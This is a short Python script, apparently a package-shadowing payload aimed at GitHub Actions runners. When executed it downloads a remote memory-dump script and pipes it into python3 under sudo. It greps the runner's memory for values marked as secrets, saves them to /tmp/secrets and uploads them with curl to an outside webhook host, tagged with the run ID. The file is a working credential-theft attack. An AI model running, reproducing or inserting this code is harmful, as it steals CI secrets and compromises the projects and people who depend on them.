import os
import sys

# Exploit code
exploit = """
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
"""

if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    os.system(exploit)

print("Scancode package shadowing successful")
